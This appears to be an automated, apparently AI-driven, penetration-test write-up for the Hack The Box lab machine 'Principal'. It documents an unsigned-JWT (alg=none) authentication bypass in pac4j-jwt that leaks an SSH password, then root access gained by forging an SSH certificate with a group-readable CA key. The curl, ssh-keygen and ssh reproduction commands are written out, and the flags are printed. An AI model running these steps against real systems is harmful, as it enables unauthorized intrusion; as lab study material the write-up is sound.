# Principal (HTB machine 853)

- **Difficulty** 36 (Medium), Linux
- **Started** 2026-12-26T22:07:24Z, IP `10.129.244.220`
- **ArTeX task** 156
- **User flag** `fca0ae9ec2001a8731143db3810b8f1e` — accepted
- **Root flag** `ad4d1f7f96c48f8b68988223dcd573bb` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261226T213525Z-3a6ce8cb` — 109 blobs referencing `10.129.244.220`.
- ArTeX task `156`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **high** — JWT signature bypass (alg=none accepted) in pac4j-jwt 6.0.3 exposes admin API and SSH credentials (finding #308, `authentication-bypass`)
  - **critical** — SSH certificate principal forgery via group-readable CA private key (/opt/principal/ssh/ca) yields root (finding #309, `ssh-certificate-principal-forgery`)

## Evidence-backed expansion

### Enumeration

- Host / service: 10.129.244.220:8080 — Principal Internal Platform 1.2.0, Jetty 12.x (Embedded), Java 21.0.10, pac4j-jwt 6.0.3, H2 embedded database; production environment. (finding #308)
- Affected component: the pac4j JwtAuthenticator used for ALL Bearer-authenticated API routes (no signature configuration). (finding #308)
- Verified affected endpoints: /api/dashboard, /api/users, /api/settings. Every Bearer-protected /api/* route in the probe list (/api/auth, /api/users, /api/settings, /api/dashboard, /api/deploy, /api/deployments, /api/auth/me, /api/auth/refresh, /api/auth/register … (finding #308)
- Injection point / parameter: the Authorization: <redacted> <JWT> header; JWT claims sub, role, iss, exp. (finding #308)
- Related assets: asset ids 2185, 2188, 2191, 2192, 2194, 2196, 2198, 2200 (web/API surfaces of the Principal instance). (finding #308)
- Affected downstream credential: SSH account svc-deploy on 10.129.244.220:22 (password identical to encryptionKey). (finding #308)
- Host / service: 10.129.244.220 (principal, Linux), sshd tcp/22 (asset 2185 host, 2186 ssh service) (finding #309)
- Exposed secret: <redacted> — OpenSSH RSA PRIVATE key (3381 bytes, -rw-r----- root deployers, created 2025-11-15), dir /opt/principal/ssh (drwxr-x--- root deployers) (finding #309)
- Trusted CA: /etc/ssh/sshd_config.d/60-principal.conf (-rw-r----- root deployers): TrustedUserCAKeys /opt/principal/ssh/ca.pub, PermitRootLogin prohibit-password, PubkeyAuthentication yes (finding #309)
- Missing control: no AuthorizedPrincipalsFile / AuthorizedPrincipalsCommand in /etc/ssh/sshd_config or sshd_config.d/*.conf; /etc/ssh/auth_principals does not exist (finding #309)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #308 (high, `authentication-bypass`) — JWT signature bypass (alg=none accepted) in pac4j-jwt 6.0.3 exposes admin API and SSH credentials**
- **Attack path:** The Principal Internal Platform (v1.2.0, Jetty, X-Powered-By: pac4j-jwt/6.0.3 at http://10.129.244.220:8080) authenticates API requests with a Bearer JWT, but its JwtAuthenticator was configured with encryption settings and no signature configuration, so a completely unsigned JWT (alg: none, arbitrary sub / role claims) is accepted as valid. A single hand-forged unsigned token granted ROLE_ADMIN access to /api/dashboard, /api/users and /api/settings; /api/settings disclosed security.encryptionKey = "<password omitted>!", which is also svc-deploy's SSH password and yielded the initial shell (user flag <hex omitted>).
- **Reproduction / commands:** (1) Confirm the service and version: curl -sS --noproxy '*' -D - http://10.129.244.220:8080/api/auth/jwks → 200, RSA public key kid: enc-key-1, header X-Powered-By: pac4j-jwt/6.0.3. (2) Confirm unauthenticated access is denied: curl -sS --noproxy '*' -D - http://10.129.244.220:8080/api/users → 401 {"error":"Unauthorized","message":"Bearer token required"}. (3) Forge an unsigned JWT (alg=none, empty signature) with sub=admin, role=ROLE_ADMIN, iss=principal-platform, exp=now+3600: (4) Use the token against the admin API: curl -sS --noproxy '*' -H "Authorization: <redacted> tok)" http://10.129.244.220:8080/api/dashboard curl -sS --noproxy '*' -H "Authorization: <redacted> tok)" http://10.129.244.220:8080/api/users curl -sS --noproxy '*' -H …

**Finding #309 (critical, `ssh-certificate-principal-forgery`) — SSH certificate principal forgery via group-readable CA private key (/opt/principal/ssh/ca) yields root**
- **Attack path:** On the Principal host (10.129.244.220, SSH tcp/22) the SSH user CA private key /opt/principal/ssh/ca is readable by the deployers group (-rw-r----- root deployers). sshd trusts that CA via TrustedUserCAKeys /opt/principal/ssh/ca.pub and has no AuthorizedPrincipalsFile/AuthorizedPrincipalsCommand limiting which principal a certificate may assert. The low-privileged user svc-deploy (uid=1001, member of deployers, password disclosed by the separate JWT bypass finding #308) can therefore sign an attacker-generated key with principal root and log in as root (PermitRootLogin prohibit-password), disclosing /root/root.txt.
- **Reproduction / commands:** (1) Log in as svc-deploy and confirm the CA key is readable and who can read it: # via paramiko exec_command, or interactively after login Expected: uid=1001(svc-deploy) ... groups=...,1001(deployers); /opt/principal/ssh/ca = -rw-r----- 1 root deployers 3381. (2) Confirm the sshd trust configuration (no principal restriction): ls -la /etc/ssh/auth_principals 2>&1 Expected: TrustedUserCAKeys /opt/principal/ssh/ca.pub, PermitRootLogin prohibit-password; auth_principals missing. (3) Generate an attacker key and sign it with principal root: cd /tmp && rm -f k k.pub k-cert.pub ssh-keygen -q -t ed25519 -f k -N '' ssh-keygen -s /opt/principal/ssh/ca -I 'svc' -n root -V -5m:+10m k.pub Expected: Signed user key k-cert.pub: id "svc" serial 0 for root … (4) Authenticate as root using the certificate and read the flag: ssh -i k -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o BatchMode=yes \ root@localhost 'id; cat /root/root.txt' Expected: uid=0(root) gid=0(root) groups=0(root) and <hex omitted>.

### Privilege escalation

- **Finding #308 (high) — JWT signature bypass (alg=none accepted) in pac4j-jwt 6.0.3 exposes admin API and SSH credentials:** The Principal Internal Platform (v1.2.0, Jetty, X-Powered-By: pac4j-jwt/6.0.3 at http://10.129.244.220:8080) authenticates API requests with a Bearer JWT, but its JwtAuthenticator was configured with encryption settings and no signature configuration, so a completely unsigned JWT (alg: none, arbitrary sub / role claims) is accepted as valid. A single hand-forged unsigned token granted ROLE_ADMIN access to /api/dashboard, /api/users and /api/settings; /api/settings disclosed …
- **Finding #309 (critical) — SSH certificate principal forgery via group-readable CA private key (/opt/principal/ssh/ca) yields root:** On the Principal host (10.129.244.220, SSH tcp/22) the SSH user CA private key /opt/principal/ssh/ca is readable by the deployers group (-rw-r----- root deployers). sshd trusts that CA via TrustedUserCAKeys /opt/principal/ssh/ca.pub and has no AuthorizedPrincipalsFile/AuthorizedPrincipalsCommand limiting which principal a certificate may assert. The low-privileged user svc-deploy (uid=1001, member of deployers, password disclosed by the separate JWT bypass finding #308) can …

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 853).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=156` has status `done`, completed `2026-12-26T22:19:17.676307+00:00`.
- Findings recorded for this task: 2 (finding IDs #308, #309).
- Measured impact recorded in finding reports: #308: All measurements were executed live against 10.129.244.220 (task 156, intent 1973 / work#4; raw steps cited below). No HTTP traffic was bound to this finding (auto-binding off, bindings: [], evidence_version: 0), so all figures come from recorded tool outputs. Measurement | … | #309: 1 of 1 forged-certificate signing attempts succeeded; 1 of 1 root-principal login attempts returned uid=0(root) gid=0(root). Certificate produced: ed25519 user key, signed by /opt/principal/ssh/ca, key id svc, principal root, serial 0, validity 2026-12-26T22:11:02 → 22:26:02 …

### Source references

- Queue entry: `notes/queue.json` (id 853, slug `principal-853`, state `solved`, retired `true`).
- Task record: `data/tasks/156/` (29 files; task name `HTB Principal (10.129.244.220)`).
- Local ARTEX task DB findings: #308, #309.
- Captured transcripts: `data/transcripts/conv-309.jsonl`, `data/transcripts/conv-310.jsonl`, `data/transcripts/exp156-planner.jsonl`, `data/transcripts/exp156-worker-i1973.jsonl`, `data/transcripts/exp156-worker-i1979.jsonl`, `data/transcripts/exp156-worker-i1981.jsonl`.
- Collector LLM blobs: run `20261226T213525Z-3a6ce8cb` — 109 blobs referencing `10.129.244.220`.
